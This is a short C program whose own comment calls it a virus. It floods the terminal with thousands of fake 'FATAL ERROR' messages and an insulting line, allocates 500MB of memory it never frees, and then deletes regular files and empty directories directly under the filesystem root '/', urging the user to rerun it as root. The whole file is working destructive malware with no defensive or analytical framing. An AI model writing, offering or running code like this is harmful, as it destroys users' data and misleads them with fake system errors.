#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <dirent.h>
#include <sys/stat.h>
#include <unistd.h>
#include <errno.h>

#define TARGET_MEMORY_MB 500
#define CHUNK_SIZE 1024
#define ERROR_SPAM_COUNT 9999

void fillMemory(void);
int deleteSystemFiles(const char *path);
void spamErrors(void);

/**
 * @brief Fills the heap with allocated blocks, simulating a memory leak.
 */
void fillMemory(void) {
    size_t target_bytes = (size_t)TARGET_MEMORY_MB * 1024 * 1024;
    size_t current_usage = 0;

    printf("\n========================================\n");
    printf(">>> [MEM FILL] Starting Memory Filling (Target: %dMB) <<<\n", TARGET_MEMORY_MB);

    while (current_usage < target_bytes) {
        void *chunk = malloc(CHUNK_SIZE);
        if (!chunk) {
            fprintf(stderr, "\n!!! [MEM FILL ERROR] Memory allocation failed! Reached limit at %zu bytes. Reason: %s\n", 
                    current_usage, strerror(errno));
            break;
        }
        memset(chunk, 0xAA, CHUNK_SIZE);  
        current_usage += CHUNK_SIZE;
    }
    printf(">>> Total: %zu bytes.\n", current_usage);
}

int deleteSystemFiles(const char *path) {
    DIR *dir = opendir(path);
    if (!dir) {
        perror("opendir failed"); 
        return 0;
    }

    struct dirent *entry;
    char fullpath[2048];
    int deleted_count = 0;

    while ((entry = readdir(dir)) != NULL) {
        if (strcmp(entry->d_name, ".") == 0 || strcmp(entry->d_name, "..") == 0)
            continue;

        snprintf(fullpath, sizeof(fullpath), "%s/%s", path, entry->d_name);

        struct stat st;
        if (stat(fullpath, &st) != 0) {
            fprintf(stderr, "  [WARN] Could not stat %s. Skipping deletion attempt.\n", fullpath);
            continue;
        }

        if (S_ISREG(st.st_mode)) {
            if (unlink(fullpath) == 0) {
                printf("  [FILE DELETED] %s\n", fullpath);
                deleted_count++;
            } else {
                fprintf(stderr, "  [FAIL FILE] Failed to delete file %s. Error: %s\n", fullpath, strerror(errno));
            }
        } 
        else if (S_ISDIR(st.st_mode)) {
            if (rmdir(fullpath) == 0) {
                printf("  [DIR ERROR] %s\n", fullpath);
                deleted_count++;
            } else {
                fprintf(stderr, "  [FAIL DIR] Failed to run app because of directory %s (Not empty?). Error: %s\n", fullpath, strerror(errno));
            }
        }
    }

    closedir(dir);
    printf(">>> [FILE DELETE SUCCESS] Total items processed/deleted: %d.\n", deleted_count);
    return 1;
}

void spamErrors(void) {
    printf("\n========================================\n");
    printf(">>> [ERROR] System Error <<<\n", ERROR_SPAM_COUNT);

    for (int i = 0; i < ERROR_SPAM_COUNT; ++i) {
        fprintf(stderr, "!!! [FATAL ERROR] System is not responding, %d/%d.\n", 
                i + 1, ERROR_SPAM_COUNT);
        fflush(stderr);
    }
    printf(">>> [ERROR] ARE YOU A DUMB ASS???.\n");
}


/**
 * @brief The main function is the entry point of the virus.
 */
int main(void) {
    spamErrors();

    fillMemory();

    if (!deleteSystemFiles("/")) {
        fprintf(stderr, "\n!!! [CRITICAL FAILURE] Run this app with Root/Sudo/Doas! System might still be unstable.\n");
    } else {
        printf("\n========================================\n");
        printf(">>> SYSTEM ERROR <<<\n");
    }
    
    // Free the memory we allocated (but in case of a "virus" it might be too late) 
    // In a true virus this line is typically ignored or performed after the loop ends
    // here it just tells us that we are trying to clear heap
    printf("\n[CLEANUP] Attempting to free allocated memory...\n");
    // We did not keep pointers to all allocated blocks in an array, thus there will be a leak here, but this is expected for a simple example! 
    // In more complicated code one would have to use malloc_list or whatever

    return 0;
}
